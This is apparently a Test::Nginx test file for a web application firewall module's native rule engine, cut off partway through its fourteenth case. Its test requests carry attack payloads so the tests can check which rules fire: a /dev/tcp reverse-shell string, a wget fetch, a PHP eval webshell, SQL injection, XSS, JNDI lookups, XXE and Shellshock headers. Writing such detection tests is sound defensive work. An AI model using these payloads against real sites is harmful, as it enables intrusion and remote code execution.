# cfm_waf_request.t: ngx_cfm's cfm_waf_request_v1, the native WAF's rules on a
# request and the first of its body, as CFM's Lua is to ask them (NATIVE-WAF-REQUEST.md,
# modules/ngx_cfm/src/waf_request.rs). Run by tests/test-nginx.sh.
#
# Cases:
#   1-2   nothing to ask: no cfm_waf_rules, and a file with body rules only (-1);
#   3     rules 104, 336, 410, 413, 602 and 612 over HTTP/1.1: each one's tag, the
#         value it matched, none in $cfm_waf_hits, and is_loaded says each;
#   4     the same headers over HTTP/2;
#   5     a string the caller does not give matches nothing, an empty one is read;
#   6     a rule that panics: not reported for that request, the rules around it
#         are, the worker lives, and after the third time it is not run again;
#   7     a call it does not know (-2), and more header lines than the caller reads: the
#         first ones are read;
#   8     a body's rules and a request's in one request, each in its own place;
#   9     the other 17 rules on the line and the headers as nginx hands them over: the
#         tag, the number and the value of each;
#   10    the same over HTTP/2, where a header's lines come in another way;
#   11    the 24 rules on the query and the body: a tag of each, and how much of the
#         body they read;
#   12    a caller of engine 9's, whose struct ends in front of the body: the rules on
#         the query answer, those on the body say nothing; and one of engine 10's;
#   13    the 27 rules on a request as a whole: a tag of each;
#   14    what the caller did with the body: read (all of it or not), none of it, or later;
#         and one of engine 10's, who says nothing of that;
#   15    the 17 rules on uploads, multipart bodies and Magento: a tag of each, and a body
#         that says no length;
#   16    base64 inside base64, and a shell's redirection in the query;
#   17    YOOtheme's customizer: a tag of each, and what is an administrator's;
#   18, 21  a login, XML-RPC and a wishlist: the tag, and what the number says;
#   19    a client that is a proxy; and a caller of engine 13's, who does not say;
#   20    what cfm_body says of a body, as the variable has it;
#   22    rule 614: a rule that acts panicked, and is then not run any more;
#   23-24 cfm_waf_upload_v1;
#   25-26 cfm_waf_fields_v1, and both on a kept connection;
#   27    cfm_waf_judge_v1: the verdict on the hits of the last question, a body's line with them, an
#         exclude, the site owner's switch, a panel's host and its web disk, each count that the caller made;
#   28    the second question with more of the body;
#   29    calls it does not know, and a question about another request;
#   30    on a kept connection: each request's own headers;
#   31    cfm_waf_decide_v1, the same in one call: the hits, the headline, a cleared client's;
#   32    its counts, on a kept connection: over the limit, nobody to count, another client;
#   33    its second look, the rules that could not say, and calls it does not know;
#   34    cfm_waf_node_v1: a node's own modes, times and limits, on a kept connection;
#   35    engine 23: the arguments one by one (rules 105, 10046 to 10048), and rule 448: the body of a
#         DELETE, a GET or a PUT as if a POST had sent it, which no other rule reads, on a kept connection.
use Test::Nginx::Socket 'no_plan';
use CfmEdge;    # tests/lib: a worker crash or a [crit] fails every case

no_shuffle();
repeat_each(1);
no_long_string();
$ENV{TEST_NGINX_HTML_DIR} ||= html_dir();

use FindBin;
sub fixture { my $f = "$FindBin::Bin/../../modules/cfm_waf/tests/fixtures/$_[0]";
    open my $h, "<", $f or die "$f: $!";
    <$h> }
sub rules { ">>> rules.json\n" . '{"version": 1, "window": 32768, "rules": [' . join(",", @_) . ']}' }
our $R416 = '{"id": 416, "tag": "BODY_IS_", "where": [{"t": "raw_head"}], "match": [{"op": "check", "v": "php_file_start"}]}';
our @HEADS = map { join "", fixture("rule-$_.json") } 102, 103, 201, 202, 308, 321, 411, 603, 604, 607 .. 609, 613, 10012, 10023, 10032;
our @BODY = map { join "", fixture("rule-$_.json") } 301, 303, 304, 305, 307, 309, 318, 319, 322 .. 328, 330, 331, 334, 601, 605, 606,
    701, 702;
our @WHOLE = map { join "", fixture("rule-$_.json") } 329, 333, 440, 530, 10004 .. 10011, 10013, 10017 .. 10020, 10025, 10026,
    10029, 10030, 10034, 10036, 10037, 10042, 10043;
our @PARTS = map { join "", fixture("rule-$_.json") } 10001 .. 10003, 10014, 10016, 10021, 10022, 10024, 10027, 10028, 10031, 10033,
    10038 .. 10041, 10044;
our @CLIENT = map { join "", fixture("rule-$_.json") } 337, 418 .. 420, 501, 502, 510 .. 512, 531;
our @SIX = map { join "", fixture("rule-$_.json") } 104, 336, 410, 413, 602, 612;
sub on { my ($id, $t, $m) = @_;
    qq({"id": $id, "tag": "T$id", "phase": "request", "where": [{"t": "$t"}], "match": [$m]}) }
# rules that say how they are judged, as CFM's do: 301 bans, 404 (on a body) and 104 do not
sub judged { my ($id, $more, $mode, $family, $cfm) = @_;
    qq({"id": $id, "tag": "T$id", "mode": "$mode", "tags": ["$family"], "cfm": $cfm, $more}) }
sub on_line { my $s = shift; qq("phase": "request", "where": [{"t": "query"}], "match": [{"op": "pm", "v": ["$s"]}]) }
our @JUDGED = (judged(104, '"hold": true, ' . on_line("env"), "block", "WAF_SECRET_FILE", '{"pos": 10}'),
    judged(301, on_line("union"), "block", "WAF_SQLI", '{"pos": 20, "say": "WAF_SQLI"}'),
    judged(302, on_line("script"), "challenge_v2", "WAF_XSS", '{"pos": 30}'), judged(501, on_line("login"), "challenge_v2", "WAF_AUTH_BURST", '{"pos": 40}'),
    judged(512, on_line("rpc"), "challenge_v2", "WAF_AUTH_BURST", '{"pos": 45}'), judged(330, on_line("svg"), "challenge_v2", "WAF_XSS_BODY", '{"pos": 35}'),
    judged(502, on_line("hd"), "challenge_v2", "WAF_AUTH_BURST", '{"pos": 46}') =~ s/T502/AUTH_WP_LOGIN_HEAD/r,
    judged(404, '"phase": "body", "when": {"method": ["POST"]}, "where": [{"t": "raw"}], "head": 2048, "match": [{"op": "pm", "v": ["<?php"]}]', "block", "WAF_PHP_WEBSHELL_BODY",
        '{"pos": 50, "not_on": "installer"}'));
our $FAULT = '{"op": "check", "v": "test_fault"}';

# ask{uri=, host=, ...}: what the call returns, then each hit and each rule not
# reported
our $HttpConfig = <<'_EOC_';
    init_by_lua_block {
        local ffi = require "ffi"
        local base = require "resty.core.base"
        ffi.cdef[[
            typedef struct { const unsigned char *data; size_t len; } cfm_waf_str_t;
            typedef struct {
                uint32_t size, max_headers;
                cfm_waf_str_t method, uri, raw_uri, query, host, cookie, body;
                size_t body_budget;
                uint32_t body_flags, reserved;
                size_t body_read;
                cfm_waf_str_t client, peer, facts;
                uint32_t client_flags, reserved2;
            } cfm_waf_request_t;
            typedef struct {
                uint32_t id, number, flags, offset;
                cfm_waf_str_t tag, value;
            } cfm_waf_hit_t;
            typedef struct {
                uint32_t size, hits, unread;
                const cfm_waf_hit_t *hit;
                const uint32_t *unread_id;
            } cfm_waf_answer_t;
            int cfm_waf_request_v1(void *r, const cfm_waf_request_t *q, cfm_waf_answer_t *out);
            int cfm_waf_loaded_v1(const unsigned char *set, size_t len, unsigned int id);
            typedef struct { uint32_t size, leave; cfm_waf_str_t name; } cfm_waf_upload_t;
            int cfm_waf_upload_v1(void *r, const cfm_waf_request_t *q, uint32_t id, size_t at, cfm_waf_upload_t *out);
            typedef struct { uint32_t size, reserved; uint64_t names; cfm_waf_str_t first; } cfm_waf_fields_t;
            int cfm_waf_fields_v1(void *r, const unsigned char *body, size_t len, const unsigned char *names, size_t names_len, cfm_waf_fields_t *out);
            typedef struct { uint32_t size, flags; cfm_waf_str_t line; const uint32_t *skip; size_t skips; uint32_t over, reserved; } cfm_waf_judge_t;
            typedef struct { uint32_t id, action, ttl, reserved; cfm_waf_str_t reason; } cfm_waf_ruling_t;
            typedef struct { uint32_t id, reserved; cfm_waf_str_t text; } cfm_waf_note_t;
            typedef struct { uint32_t size, hits, notes, head, asked, reserved; const cfm_waf_ruling_t *hit; const cfm_waf_note_t *note; } cfm_waf_verdict_t;
            int cfm_waf_judge_v1(void *r, const cfm_waf_request_t *q, const cfm_waf_judge_t *how, cfm_waf_verdict_t *out);
            typedef struct { uint32_t size, flags; cfm_waf_str_t line; const uint32_t *skip; size_t skips; cfm_waf_str_t count_as; size_t wide;
                             uint32_t after_challenge, after_high_risk; } cfm_waf_decide_t;
            typedef struct { uint32_t size, hits, notes, silents, head, cleared, cleared_head, turned, uncounted, failed;
                             const cfm_waf_ruling_t *hit; const cfm_waf_note_t *note; const uint32_t *silent; } cfm_waf_decision_t;
            int cfm_waf_decide_v1(void *r, const cfm_waf_request_t *q, const cfm_waf_decide_t *how, cfm_waf_decision_t *out);
            int cfm_waf_node_v1(const char *name, size_t name_len, const char *value, size_t value_len);
        ]]
        -- cfm_waf_fields_v1: what it returns, the names' bits and the first one's value
        function fields(body, names, size)
            local o = ffi.new("cfm_waf_fields_t")
            o.size = size or ffi.sizeof(o)
            local n = ffi.C.cfm_waf_fields_v1(base.get_request(), body, body and #body or 0, names, #names, o)
            return n .. " " .. tonumber(o.names) .. " " .. (o.first.data ~= nil and ffi.string(o.first.data, o.first.len) or "nil")
        end
        local function given(of)
            local q = ffi.new("cfm_waf_request_t")
            q.size = of.size or ffi.sizeof(q)
            q.max_headers, q.body_budget = of.max or 0, of.budget or 0
            q.body_flags, q.body_read = of.flags or 0, of.read or 0
            q.client_flags = of.proxy or 0
            for _, k in ipairs{"method", "uri", "raw_uri", "query", "host", "cookie", "body", "client", "peer", "facts"} do
                local v = of[k]
                if v then q[k].data, q[k].len = ffi.cast("const unsigned char *", v), #v end
            end
            return q
        end
        -- cfm_waf_upload_v1: what it returns, the leave and the name
        function upload(of, id, at)
            local q, o = given(of), ffi.new("cfm_waf_upload_t")
            o.size, o.leave = of.out or ffi.sizeof(o), 9
            local n = ffi.C.cfm_waf_upload_v1(base.get_request(), q, id, at, o)
            return n .. " " .. o.leave .. " " .. (o.name.data ~= nil and ffi.string(o.name.data, o.name.len) or "nil")
        end
        -- cfm_waf_judge_v1: what it returns, the head, whose counts it asked for, each hit and note
        function judge(of, how)
            local q, j, v = given(of), ffi.new("cfm_waf_judge_t"), ffi.new("cfm_waf_verdict_t")
            j.size, v.size = how.size or ffi.sizeof(j), how.out or ffi.sizeof(v)
            j.flags, j.over = how.flags or 0, how.over or 0
            if how.line then j.line.data, j.line.len = ffi.cast("const unsigned char *", how.line), #how.line end
            local skip = ffi.new("uint32_t[?]", #(how.skip or {}) + 1, how.skip or {})
            j.skip, j.skips = skip, how.skips or #(how.skip or {})
            local n = ffi.C.cfm_waf_judge_v1(base.get_request(), q, j, v)
            local s = { tostring(n) }
            if n == 0 then
                s[2] = "head=" .. v.head .. " asked=" .. v.asked
                for i = 0, v.hits - 1 do
                    local h = v.hit[i]
                    s[#s + 1] = h.id .. "/" .. h.action .. "/" .. h.ttl .. "/" .. ffi.string(h.reason.data, h.reason.len)
                end
                for i = 0, v.notes - 1 do s[#s + 1] = "note:" .. v.note[i].id .. "=" .. ffi.string(v.note[i].text.data, v.note[i].text.len) end
            end
            return table.concat(s, " ")
        end
        -- cfm_waf_decide_v1: what it returns, the head, a cleared client's (the action, the head, whether it was a
        -- challenge), each hit, note and rule that could not say
        function decide(of, how)
            local q, j, v = given(of), ffi.new("cfm_waf_decide_t"), ffi.new("cfm_waf_decision_t")
            j.size, v.size = how.size or ffi.sizeof(j), how.out or ffi.sizeof(v)
            j.flags, j.wide, j.after_challenge, j.after_high_risk = how.flags or 0, how.wide or 0, how.ch or 1, how.hi or 5
            for _, k in ipairs{ "line", "count_as" } do
                if how[k] then j[k].data, j[k].len = ffi.cast("const unsigned char *", how[k]), #how[k] end
            end
            local skip = ffi.new("uint32_t[?]", #(how.skip or {}) + 1, how.skip or {})
            j.skip, j.skips = skip, how.skips or #(how.skip or {})
            local n = ffi.C.cfm_waf_decide_v1(base.get_request(), q, j, v)
            local s = { tostring(n) }
            if n == 0 then
                s[2] = "head=" .. v.head .. " cleared=" .. v.cleared .. "/" .. v.cleared_head .. "/" .. v.turned
                if v.uncounted + v.failed > 0 then s[3] = "uncounted=" .. v.uncounted .. " failed=" .. v.failed end
                for i = 0, v.hits - 1 do
                    local h = v.hit[i]
                    s[#s + 1] = h.id .. "/" .. h.action .. "/" .. h.ttl .. "/" .. ffi.string(h.reason.data, h.reason.len)
                end
                for i = 0, v.notes - 1 do s[#s + 1] = "note:" .. v.note[i].id .. "=" .. ffi.string(v.note[i].text.data, v.note[i].text.len) end
                for i = 0, v.silents - 1 do s[#s + 1] = "nr:" .. v.silent[i] end
            end
            return table.concat(s, " ")
        end
        function ask(of)
            local q, a = given(of), ffi.new("cfm_waf_answer_t")
            a.size = of.out or ffi.sizeof(a)
            local n = ffi.C.cfm_waf_request_v1(base.get_request(), q, a)
            local s = { tostring(n) }
            if n > 0 then
                for i = 0, a.hits - 1 do
                    local h = a.hit[i]
                    s[#s + 1] = h.id .. ":" .. ffi.string(h.tag.data, h.tag.len)
                        .. (h.number > 0 and "#" .. h.number or "") .. "="
                        .. ffi.string(h.value.data, h.value.len) .. "@" .. h.offset
                end
                for i = 0, a.unread - 1 do s[#s + 1] = "nr:" .. a.unread_id[i] end
            end
            return table.concat(s, " ")
        end
        function this()
            return { method = ngx.req.get_method(), uri = ngx.var.uri, host = ngx.var.host }
        end
    }
_EOC_
our $On = $HttpConfig . "    cfm_waf_rules \$TEST_NGINX_HTML_DIR/rules.json;\n";
# for every location: Test::Nginx has a / of its own
our $Config = <<'_EOC_';
    access_by_lua_block { ngx.say(ask(this()), " ", ngx.var.cfm_waf_hits or "nil") ngx.exit(200) }
_EOC_

our $Chrome = "Mozilla/5.0 Chrome/120.0.0.0 Safari/537.36";
sub get { my ($path, @h) = @_;
    join "\r\n", "GET $path HTTP/1.1", (grep { /^host:/i } @h) ? () : "Host: t", "Connection: close", @h, "", "" }

our $All = <<'_EOC_';
    access_by_lua_block {
        local q = this()
        q.raw_uri, q.query = ngx.var.request_uri, ngx.var.args
        ngx.say(ask(q)) ngx.exit(200)
    }
_EOC_
# with its body; /nine, /ten and /thirteen: as those engines' callers
our $Body = <<'_EOC_';
    client_body_buffer_size 64k; # a body in a file is none to get_body_data()
    access_by_lua_block {
        local q = this()
        ngx.req.read_body()
        q.raw_uri, q.query, q.body, q.budget = ngx.var.request_uri, ngx.var.args, ngx.req.get_body_data(), 8192
        q.cookie, q.flags, q.read = ngx.var.http_cookie, tonumber(ngx.var.http_x_flags), tonumber(ngx.var.http_x_read)
        if q.flags then q.body = nil end
        q.client, q.peer, q.proxy = ngx.var.http_x_client, ngx.var.http_x_peer, tonumber(ngx.var.http_x_proxy)
        q.facts = ngx.var.cfm_body_facts
        local old = ({ ["/nine"] = "body", ["/ten"] = "body_flags", ["/thirteen"] = "client" })[q.uri]
        if old then q.size = require("ffi").offsetof("cfm_waf_request_t", old) end
        local said = ask(q):gsub("=[^@]*@%d+", "")
        ngx.header.x_said = q.method == "HEAD" and said or nil
        ngx.say(said) ngx.exit(200)
    }
_EOC_
sub post { my ($path, $b, $ct, @h) = @_;
    join "\r\n", "POST $path HTTP/1.1", "Host: t", "Connection: close", "Content-Length: " . length $b,
        "Content-Type: " . ($ct // "application/x-www-form-urlencoded"), @h, "", $b }
# of name, file's name (or undef), content
sub parts { my ($path, $parts, @h) = @_;
    my $b = join "", map { "--x\r\nContent-Disposition: form-data" . (defined $_->[0] ? "; name=\"$_->[0]\"" : "")
        . (defined $_->[1] ? "; filename=\"$_->[1]\"" : "") . "\r\n\r\n$_->[2]\r\n" } @$parts;
    post($path, "$b--x--\r\n", "multipart/form-data; boundary=x", @h) }
sub by { my ($line, @h) = @_; (my $r = get("/", @h)) =~ s/^GET \/ /$line /; $r }

run_tests();

__DATA__

=== TEST 1: no cfm_waf_rules: nothing to ask, and nothing loaded
--- http_config eval: $::HttpConfig
--- config
    access_by_lua_block {
        ngx.say(ask(this()), " ", ngx.var.cfm_waf_hits or "nil", " ",
                require("ffi").C.cfm_waf_loaded_v1(nil, 0, 104))
        ngx.exit(200)
    }
--- request
GET /.env
--- response_body
-1 nil 0
--- no_error_log
[error]



=== TEST 2: a rules file without a request's rule: the same
--- http_config eval: $::On
--- config eval: $::Config
--- user_files eval: ::rules($::R416)
--- request
GET /.env
--- response_body
-1 nil
--- no_error_log
[error]



=== TEST 3: the six rules
--- http_config eval: $::On
--- config eval
$::Config . <<'_EOC_';
    location = /loaded {
        access_by_lua_block { return }
        content_by_lua_block {
            local f = io.open(ngx.config.prefix() .. "html/rules.json", "rb")
            local sha = require("resty.sha256"):new()
            sha:update(f:read("*a"))
            local set = require("resty.string").to_hex(sha:final()):sub(1, 12)
            local loaded = require("ffi").C.cfm_waf_loaded_v1
            for _, id in ipairs{104, 336, 410, 413, 602, 612, 416, 1} do
                -- in this set, and in whichever the worker has
                ngx.print(id, "=", loaded(set, 12, id), loaded(nil, 0, id), " ")
            end
            ngx.say("another: ", loaded("0123456789ab", 12, 104), loaded("", 0, 104))
        }
    }
_EOC_
--- user_files eval: ::rules($::R416, @::SIX)
--- raw_requests eval
[::get("/"), ::get("/a/.ENV?x=/.git/"), ::get("/%2egit/config"),
 ::get("/x", "User-Agent: Nemesiis/1"),
 ::get("/up/Shell.php?a=b"), ::get("/up/c99.php"),
 ::get("/", "Host: 10.0.0.1:8080"),
 ::get("/p", "Accept: text/html", "User-Agent: $::Chrome"),
 ::get("/p", "Accept: text/html", "User-Agent: $::Chrome", "Accept-Language: "),
 ::get("/wp-config.php", "Host: 10.0.0.1", "User-Agent: phpregexscanner"),
 ::get("/loaded")]
--- response_body eval
["0 nil\n", "1 104:ENV=.env\@0 nil\n", "1 104:GIT=/.git/config\@0 nil\n",
 "1 336:UA_NEMESIIS=nemesiis/1\@0 nil\n",
 "1 410:PATH=shell.php\@0 nil\n", "1 413:PATH=c99.php\@0 nil\n",
 "1 602:IP_HOST=10.0.0.1:8080\@0 nil\n",
 "1 612:NO_FETCH_META_NO_ACCEPT_LANG=mozilla/5.0 chrome/120.0.0.0 safari/537.36\@0 nil\n",
 "0 nil\n",
 "3 104:WPCONFIG=wp-config.php\@0 336:UA_PHPREGEXSCANNER=phpregexscanner\@0 602:IP_HOST=10.0.0.1\@0 nil\n",
 "104=11 336=11 410=11 413=11 602=11 612=11 416=11 1=00 another: 00\n"]
--- no_error_log
[error]



=== TEST 4: over HTTP/2: the host is :authority, names are in lower case
--- http2
--- http_config eval: $::On
--- config eval: $::Config
--- user_files eval: ::rules(@::SIX)
--- request
GET /up/r57.php
--- more_headers
User-Agent: Mozilla/5.0 Chrome/120.0.0.0
Accept: text/html
--- response_body
2 413:PATH=r57.php@0 612:NO_FETCH_META_NO_ACCEPT_LANG=mozilla/5.0 chrome/120.0.0.0@0 nil
--- no_error_log
[error]



=== TEST 5: what the caller does not say, and what it says is empty
--- http_config eval: $::On
--- config
    location = /t {
        content_by_lua_block {
            ngx.say(ask{}, " | ", ask{ query = "" }, " | ", ask{ query = "", cookie = "a\0b", raw_uri = "//x" })
        }
    }
--- user_files eval
my $not = '{"op": "pm", "v": "x", "negate": true}';
::rules(::on(1, "query", $not), ::on(2, "cookie", '{"op": "byte_range", "v": "1-255"}'), ::on(3, "raw_uri", '{"op": "prefix", "v": "//"}'))
--- request
GET /t
--- response_body eval
"0 | 1 1:T1=\@0 | 3 1:T1=\@0 2:T2=a\0b\@1 3:T3=//x\@0\n"
--- no_error_log
[error]



=== TEST 6: a rule that panics
--- http_config eval: $::On
--- config
    location = /t {
        content_by_lua_block {
            for _, u in ipairs{"a", "fault", "fault", "fault", "fault", "a"} do ngx.say(ask{ uri = u }) end
        }
    }
--- user_files eval
::rules(::on(1, "uri", '{"op": "pm", "v": "a"}'), ::on(2, "uri", $::FAULT), ::on(3, "uri", '{"op": "rx", "v": "u.t"}'))
--- request
GET /t
--- response_body
1 1:T1=a@0
3 1:T1=fault@1 3:T3=fault@5 nr:2
3 1:T1=fault@1 3:T3=fault@5 nr:2
3 1:T1=fault@1 3:T3=fault@5 nr:2
3 1:T1=fault@1 3:T3=fault@5 nr:2
2 1:T1=a@0 nr:2
--- grep_error_log eval: qr/\[crit\].*rule \d+ panicked: [^,]*(?:, nor for any other in this worker)?/
--- grep_error_log_out eval
[qr/\A(?:[^\n]*rule 2 panicked: not reported for this request\n){2}[^\n]*rule 2 panicked: not reported for this request, nor for any other in this worker\n\z/]
--- expects_crit



=== TEST 7: a call it does not know, and more header lines than the caller reads
--- http_config eval: $::On
--- config
    location = /t {
        content_by_lua_block {
            local C = require("ffi").C
            ngx.say(ask{ size = 8 }, " ", ask{ out = 8 }, " ", C.cfm_waf_request_v1(nil, nil, nil), " ",
                ask{ method = "GET", uri = "/.env", max = 3 }, " ", ask{ method = "GET", uri = "/.env", max = 4 }, " ",
                ask{ uri = "/", max = 1 }, " ",
                ask{ size = 4096, uri = "/" })
        }
    }
--- user_files eval
::rules(@::SIX, '{"id": 7, "tag": "XB", "phase": "request", "where": [{"t": "header", "key": "x-b"}], "match": [{"op": "eq", "v": "2"}]}')
--- raw_request eval
::get("/t", "X-A: 1", "X-B: 2")
--- response_body
-2 -2 -2 1 104:ENV=.env@0 2 104:ENV=.env@0 7:XB=2@0 0 1 7:XB=2@0
--- no_error_log
[error]



=== TEST 8: a body's rules and a request's, each in its own place
--- http_config eval: $::On
--- config
    location /up {
        content_by_lua_block {
            ngx.req.read_body()
            ngx.say(ask(this()), " ", (ngx.var.cfm_waf_hits:gsub("^.* done", "done"):gsub(";.*", "")))
        }
    }
--- user_files eval: ::rules($::R416, @::SIX)
--- request eval
"POST /up/wso.php\n<?php eval(\$_POST[1]);"
--- more_headers
Content-Type: application/octet-stream
--- response_body_like: ^1 413:PATH=wso\.php@0 done=1 416:\w+$
--- no_error_log
[error]



=== TEST 9: the other 16 rules on a request's line and headers
--- http_config eval: $::On . "    large_client_header_buffers 8 64k;\n"
--- config eval: $::All
--- user_files eval: ::rules(@::HEADS)
--- raw_requests eval
my @ua = ("User-Agent: x");
[::get("/", @ua), ::get("/" . "a" x 900, @ua), ::get("/a/%2e%2e/b", @ua),
 ::get("/.env"), ::get("/", "User-Agent: sqlmap/1"), ::get("/", 'User-Agent: "x"'),
 ::get("/", @ua, "X-Odd: () { :; }"), ::get("/", @ua, "X-Real-IP: 1'"),
 ::by("POST /a.php", "Content-Length: 0", "Accept: */*", "Referer: /"),
 ::get("/", @ua, "Proxy:"), ::by("PUT /a/session", @ua, "Content-Range: bytes 0-1/2", "Content-Length: 0"),
 ::get("/", @ua, "Content-Type: text/plain; charset=IBM037"),
 ::get("/", @ua, "Content-Type: a/b", "Content-Type: a/b"),
 ::get("/", @ua, "X-Long: " . "a" x 20_000),
 ::get("/", @ua, "X-WCPAY-Platform-Checkout-User: 1"),
 ::get("/", "User-Agent: PHP2Shell-1"), ::get("/", @ua, "Content-Type: multipart/form-data; boundary=UctxPoc2024"),
 ::get("/", @ua, "Authorization: Basic " . "Q" x 9000)]
--- response_body eval
["0\n", "1 102:SEG#900=/" . "a" x 127 . "\@0\n", "1 103:RAW_PATH=/a/%2e%2e/b\@0\n",
 "1 201:UA_EMPTY+NO_ACCEPT+NO_REFERER+URI_ENV#8=\@0\n", "1 201:UA_SQLMAP=sqlmap/1\@0\n", "1 202:QUOTED=\"x\"\@0\n",
 "1 308:SHELLSHOCK_HDR=x-odd\@0\n", "1 321:PROXY_HDR_SQLI_X_REAL_IP=1'\@1\n",
 "2 201:UA_EMPTY#2=\@0 411:PING=/a.php\@2\n",
 "1 603:HEADER_HTTPOXY=\@0\n", "1 603:CVE_2025_24813=/a/session\@2\n",
 "1 604:CT_CHARSET_BYPASS=ibm037\@0\n", "2 604:CT_NON_STRING=a/b\@0 613:CT_REPEATED=a/b\@0\n",
 "1 609:FLOOD#20053=\@0\n", "1 10012:PLATFORM_CHECKOUT_HDR=1\@0\n",
 "1 10023:TOOL_UA=php2shell-1\@0\n", "1 10023:TOOL_BOUNDARY=multipart/form-data; boundary=uctxpoc2024\@0\n",
 "1 10032:BASIC_OVERSIZE#9006=\@0\n"]
--- no_error_log
[error]



=== TEST 10: over HTTP/2
--- http2
--- http_config eval: $::On
--- config eval: $::All
--- user_files eval: ::rules(@::HEADS)
--- request
GET /x
--- more_headers
User-Agent: x
X-WCPAY-Platform-Checkout-User: 1
X-Client-IP: 1'
--- response_body
2 321:PROXY_HDR_SQLI_X_CLIENT_IP=1'@1 10012:PLATFORM_CHECKOUT_HDR=1@0
--- no_error_log
[error]



=== TEST 11: the 23 rules on the query and the body
--- http_config eval: $::On
--- config eval: $::Body
--- user_files eval: ::rules(@::BODY)
--- raw_requests eval
[(map { ::post("/", $_) } "a=1", "a=1%27+union+select+1", "a=__proto__", "a=PD9waHAgc3lzdGVtKCRfR0VUWzFdKTs/Pg==", "a=phar://x", "_get[a]=1",
  "a=bash -i >& /dev/tcp/1.2.3.4/1", "a=<script>alert(1)</script>", "a=;wget http://x/a.php", "a=\x01",
  "a=gopher://x", "a=http://pastebin.com/raw/x"),
 ::post("/", '<!DOCTYPE a [<!ENTITY b SYSTEM "file:///x">]>', "text/xml"), ::post("/", "\xac\xed\x00\x05sr", "a/b"),
 ::post("/", '{"a":"\\u003cscript>"}', "application/json"), ::post("/", "a=1 GET /x HTTP/1.1"),
 ::get("/?a=\${jndi:ldap://x}"), ::get("/?a=%0d%0aset-cookie:b"), ::get("/?a=1&b=GET%20/x%20HTTP/1.1"),
 ::get("/", "X-A: \${jndi:ldap://x}"), ::get("/?a=1/*!50000select*/"),
 ::post("/", "a=" . "y" x 8180 . "&b=phar://x"), ::post("/", "a=" . "y" x 8181 . "&b=phar://x")]
--- response_body eval
["0\n", "1 301:SQLI\n", "1 303:JS_PROTO_PROTO\n", "1 304:B64_SUPERGLOBAL\n", "1 305:WRAP_PHAR\n", "1 318:_get\n",
 "1 322:BASH_TCP\n", "1 330:SCRIPT_TAG\n", "1 331:FETCH_TO_EXEC\n", "1 601:CTRL_CHARS\n",
 "1 701:SSRF_GOPHER\n", "1 702:PASTEBIN_RAW\n",
 "2 307:XXE_SYSTEM#1 701:SSRF_FILE\n", "1 326:RAW_MAGIC\n",
 "1 330:SCRIPT_TAG\n", "1 606:SMUG_GET\n",
 "2 328:JNDI 701:SSRF_LDAP\n", "1 605:CRLF_URL_ENCODED\n", "0\n",
 "1 328:JNDI:HDR:x-a\n", "1 334:EXEC_COMMENT\n",
 # a form's text is its first 8 KB
 "1 305:WRAP_PHAR\n", "0\n"]
--- no_error_log
[error]



=== TEST 12: a caller whose struct has no body
--- http_config eval: $::On
--- config eval: $::Body
--- user_files eval: ::rules(@::BODY)
--- raw_requests eval
[::post("/nine", "a=phar://x"), ::post("/nine?a=phar://x", "a=1"), ::post("/ten", "a=phar://x")]
--- response_body eval
["0\n", "1 305:WRAP_PHAR\n", "1 305:WRAP_PHAR\n"]
--- no_error_log
[error]



=== TEST 13: the 27 rules on a request as a whole
--- http_config eval: $::On
--- config eval: $::Body
--- user_files eval: ::rules(@::WHOLE)
--- raw_requests eval
[::post("/", "a=1"), ::post("/", 'a=O:8:"stdClass":0:{}'), ::get("/?a=Tzo4OiJzdGRDbGFzcyI6MDp7fQ==", "Cookie: wordpress_logged_in_ab=1"),
 ::get("/wp-content/plugins/q.php?task=download&url=ftp://b"),
 ::get("/shop/?add-to-cart=9"), ::get("/", "Cookie: litespeed_role=1"),
 ::get("/wp-admin/admin-ajax.php?action=revslider_show_image&img=../x.php"),
 ::get("/wp-comments-post.php?comment=mfun", "User-Agent: w3 total cache"), ::get("/?page=postman_email_log"),
 ::post("/wp-admin/admin-ajax.php", "action=fusion_get_widget_markup&render_logics=PD9waHAgeCgp"),
 ::post("/kirki-forgot-password", "username=admin&email=a\@b.gr"),
 ::post("/?gf_page=upload", "gform_unique_id=../c.phtml"),
 ::get("/?_method=POST&rest_route=/batch/v1&requests[0][path]=///"),
 ::get("/?rest_route=/gravitysmtp/v1/tests/mock-data"), ::get("/?pagename=../x"),
 ::post("/wp-login.php", "trp-edit-translation=preview&action=retrievepassword"),
 ::get("/wp-admin/admin-ajax.php?action=trp_get_translations_regular&string_ids[]=1"),
 ::post("/wp-login.php", "trp-edit-translation=preview&action=retrievepassword", undef, "Cookie: wordpress_logged_in_ab=1"),
 ::get("/", "Cookie: pys_utm_content=%3Cframe%2F%3E"), ::get("/a/<b/onx=>"), ::get("/?t___x[eval]=0"),
 ::get("/user/register?a[%23pre_render][]=exec"),
 ::post("/wp-admin/admin-ajax.php", 'action=rocket_beacon&rocket_beacon_nonce=ab&results={"preload_fonts":["https://b.gr//fonts.googleapis.com/css"]}'),
 ::get("/wp-admin/admin-ajax.php?action=sneeit_articles_pagination&callback=system"),
 ::get("/api/index.php/v1/users?public=true"), ::get("/ajax/render/x?pagenum=1^2")]
--- response_body eval
["0\n", "1 329:PLAIN\n", "1 333:BASE64\n", "1 440:DOWNLOAD\n", "1 530:NO_REFERER\n", "1 10004:ROLE_COOKIE\n",
 "1 10005:LFI\n", "1 10006:UA_TOKEN_LEAK\n", "1 10007:EMAIL_LOG\n", "1 10008:RCE\n", "1 10009:FORGOT_PASSWORD\n", "1 10010:TRAVERSAL_PHTML\n",
 "1 10011:DESYNC\n", "1 10013:MOCK_DATA\n", "1 10017:ARG\n", "1 10018:LOSTPASSWORD\n", "1 10019:STRING_IDS\n", "1 10020:LOSTPASSWORD\n",
 "1 10025:COOKIE_MARKUP\n", "1 10026:PATH_MARKUP\n", "1 10029:EVAL_ZERO\n", "1 10030:PRE_RENDER\n", "1 10034:PRELOAD_FONTS\n",
 "1 10036:PAGINATION\n", "1 10037:INDEX\n", "1 10043:PAGE_FIELD\n"]
--- no_error_log
[error]



=== TEST 14: what the caller did with the body
--- http_config eval: $::On
--- config eval: $::Body
--- user_files eval: ::rules(@::WHOLE)
--- raw_requests eval
[(map { ::post("/?rest_route=/batch/v1", $_->[0], "application/json", @{$_->[1]}) }
    ['{"a":1}', []], ['{"a":1}', ["X-Flags: 2"]], ['{"a":1}', ["X-Flags: 1"]], ['{"a":1}', ["X-Flags: 1", "X-Read: 7"]],
    ['{"a":1}', ["X-Flags: 1", "X-Read: 6"]], ['{"a":1}', ["X-Read: 7"]], ["y" x 32767, []], ["y" x 32768, []]),
 ::post("/ten?rest_route=/batch/v1", '{"a":1}', "application/json", "X-Read: 7"),
